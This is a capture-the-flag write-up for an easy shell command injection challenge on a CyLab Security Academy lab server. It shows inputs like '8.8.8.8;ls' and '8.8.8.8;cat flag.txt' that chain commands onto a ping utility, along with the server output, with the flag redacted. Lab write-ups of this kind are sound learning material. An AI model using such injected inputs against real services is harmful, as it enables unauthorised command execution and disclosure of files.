# ping-cmd #

## Overview ##

Difficulty: Easy

Category: [General Skills](../)

Tags: `#generalskills #commandinjection #shellinjection #shellcommandinjection`

## Description ##

Can you make the server reveal its secrets? It seems to be able to ping Google DNS, but what happens if you get a little creative with your input?

## Solution ##

Connecting to the challenge server and firstly trying clean input as a test:

    $ nc xebec.cylabacademy.net 13427
    Enter an IP address to ping! (We have tight security because we only allow '8.8.8.8'): 8.8.8.8
    PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
    64 bytes from 8.8.8.8: icmp_seq=1 ttl=115 time=9.81 ms
    64 bytes from 8.8.8.8: icmp_seq=2 ttl=115 time=9.97 ms
    
    --- 8.8.8.8 ping statistics ---
    2 packets transmitted, 2 received, 0% packet loss, time 1001ms
    rtt min/avg/max/mdev = 9.925/9.938/9.952/0.013 ms

With the assumption our input forms an argument to the `ping` shell command, attempting to chain an `ls` command using the `;` separator we get:

    $ nc xebec.cylabacademy.net 13427
    Enter an IP address to ping! (We have tight security because we only allow '8.8.8.8'): 8.8.8.8;ls
    PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
    64 bytes from 8.8.8.8: icmp_seq=1 ttl=115 time=9.93 ms
    64 bytes from 8.8.8.8: icmp_seq=2 ttl=115 time=9.95 ms

    --- 8.8.8.8 ping statistics ---
    2 packets transmitted, 2 received, 0% packet loss, time 1001ms
    rtt min/avg/max/mdev = 9.925/9.938/9.952/0.013 ms
    flag.txt
    script.sh

Our `ls` command was injected successfully and given our `flag.txt` file is in the current folder we can try to dump its contents by injecting a `cat flag.txt` command:

    $ nc xebec.cylabacademy.net 13427
    Enter an IP address to ping! (We have tight security because we only allow '8.8.8.8'): 8.8.8.8;cat flag.txt
    PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
    64 bytes from 8.8.8.8: icmp_seq=1 ttl=115 time=10.2 ms
    64 bytes from 8.8.8.8: icmp_seq=2 ttl=115 time=10.1 ms
    
    --- 8.8.8.8 ping statistics ---
    2 packets transmitted, 2 received, 0% packet loss, time 1001ms
    rtt min/avg/max/mdev = 10.093/10.147/10.202/0.054 ms
    academy{...........redacted.............}

Where the actual flag value has been redacted for the purposes of this write up.

(Having missed the picoCTF-2026 event, I'm still slowly working my way through the challenges in my own time - by this time picoCTF has moved its new CyLab Security Academy home)
